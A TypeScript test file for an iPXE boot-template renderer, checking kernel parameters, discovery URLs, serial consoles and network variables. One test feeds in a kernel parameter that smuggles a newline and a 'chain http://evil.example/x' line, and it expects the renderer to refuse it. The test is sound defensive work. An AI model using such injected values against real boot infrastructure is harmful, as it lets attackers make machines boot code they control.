import { join } from 'node:path';

import { describe, expect, it } from 'vitest';

import { IpxeTemplateRenderer, type RenderDiscoveryArgs } from '../ipxe-renderer.service';
import type { IpxeConfig } from '../ipxe.config';

const REAL_ASSETS_DIR = join(process.cwd(), 'assets', 'ipxe');

function realRenderer(): IpxeTemplateRenderer {
  const config: IpxeConfig = {
    zctrlUrl: 'https://bridge.example',
    environment: 'test',
    discoveryPlatformSlug: 'brokkr-discovery',
    finalBuildsDir: '/opt/brokkr/ipxe-builds',
    assetsDir: REAL_ASSETS_DIR,
  };
  return new IpxeTemplateRenderer(config, async () => null);
}

function args(overrides: Partial<RenderDiscoveryArgs> = {}): RenderDiscoveryArgs {
  return {
    arch: 'amd64',
    platform: 'efi',
    device_id: '12121212-1212-1212-1212-121212121212',
    serial_port: null,
    job_id: 'j',
    kernel_network: [],
    kernel_params: [],
    flavor: 'full',
    ...overrides,
  };
}

describe('brokkr_live.ipxe.njk (real template) kernel_params', () => {
  // the words must reach the kernel line itself, a stalled live boot never gets far enough to report one missing
  it('adds each kernel param to the kernel line, and nothing without one', async () => {
    expect(
      await realRenderer().render_discovery(args({ kernel_params: ['pci=realloc=off', 'pci=noats'] })),
    ).toContain('  pci=realloc=off \\\n  pci=noats \\\n  nohibernate');
    expect(await realRenderer().render_discovery(args())).not.toContain('pci=');
  });

  // the words come from an operator-edited column: one that could add script lines must stop the render
  it('refuses a kernel param that would rewrite the boot script', async () => {
    await expect(
      realRenderer().render_discovery(args({ kernel_params: ['pci=noats\nchain http://evil.example/x'] })),
    ).rejects.toThrow(/kernel parameter/);
  });
});

describe('brokkr_live.ipxe.njk (real template) — flavor in every discovery url', () => {
  it('points the kernel, iso and initrd at the light tree for the light flavor', async () => {
    const out = await realRenderer().render_discovery(args({ flavor: 'light' }));

    expect(out).toContain('kernel https://bridge.example/api/discovery/light/amd64/vmlinuz?mac=${netX/mac}##params');
    expect(out).toContain('url=https://bridge.example/api/discovery/light/amd64/brokkr-discovery.iso \\');
    expect(out).toContain('initrd https://bridge.example/api/discovery/light/amd64/initrd.img?mac=${netX/mac}##params');
    expect(out).not.toMatch(/api\/discovery\/amd64\//);
  });

  it('hands the job id to the initramfs as its own kernel parameter and never as an iso url query', async () => {
    const out = await realRenderer().render_discovery(args({ job_id: 'j' }));

    expect(out).toContain('brokkr.job_id=j \\');
    expect(out).not.toContain('.iso?');
  });

  it('carries no job id parameter when the boot has no job', async () => {
    const out = await realRenderer().render_discovery(args({ job_id: '' }));

    expect(out).toContain('url=https://bridge.example/api/discovery/full/amd64/brokkr-discovery.iso \\');
    expect(out).not.toContain('brokkr.job_id=');
    expect(out).not.toContain('.iso?');
  });

  it('points every discovery url at the full tree for the full flavor', async () => {
    const out = await realRenderer().render_discovery(args({ flavor: 'full', arch: 'arm64' }));

    const discoveryUrls = out.match(/https:\/\/bridge\.example\/api\/discovery\/[^\s#]+/g) ?? [];
    expect(discoveryUrls).toHaveLength(3);
    for (const url of discoveryUrls) {
      expect(url).toMatch(/^https:\/\/bridge\.example\/api\/discovery\/full\/arm64\//);
    }
  });
});

describe('brokkr_live.ipxe.njk (real template) — serial console on the kernel line', () => {
  it('names the arm64 uart when the record has no serial port', async () => {
    const out = await realRenderer().render_discovery(args({ arch: 'arm64' }));

    expect(out).toContain('console=ttyAMA0,115200n8 \\');
    expect(out).toContain('earlyprintk=ttyAMA0,115200 \\');
    expect(out).toContain('earlycon=ttyAMA0,115200 \\');
  });

  it('names ttyS0 on amd64 when the record has no serial port', async () => {
    const out = await realRenderer().render_discovery(args({ arch: 'amd64' }));

    expect(out).toContain('console=ttyS0,115200n8 \\');
    expect(out).not.toContain('ttyAMA0');
  });

  it('keeps only the vga console for a purge_ttys device so a board with a dead uart interrupt cannot block boot on serial writes', async () => {
    const out = await realRenderer().render_discovery(args({ serial_port: 'ttyS1', purge_ttys: true }));

    expect(out).toContain('console=tty0 \\');
    expect(out).not.toMatch(/console=ttyS|earlycon=|earlyprintk=/);
  });
});

describe('brokkr_live.ipxe.njk (real template) — station network params', () => {
  it('reads the station ip from the booting nic, since the embedded autoexec populates an ipmi block that a bare ${ip} resolves to', async () => {
    const out = await realRenderer().render_discovery(args());

    expect(out).toContain('bdi.station_ip=${netX/ip} \\');
    expect(out).not.toContain('${ip}');
  });
});
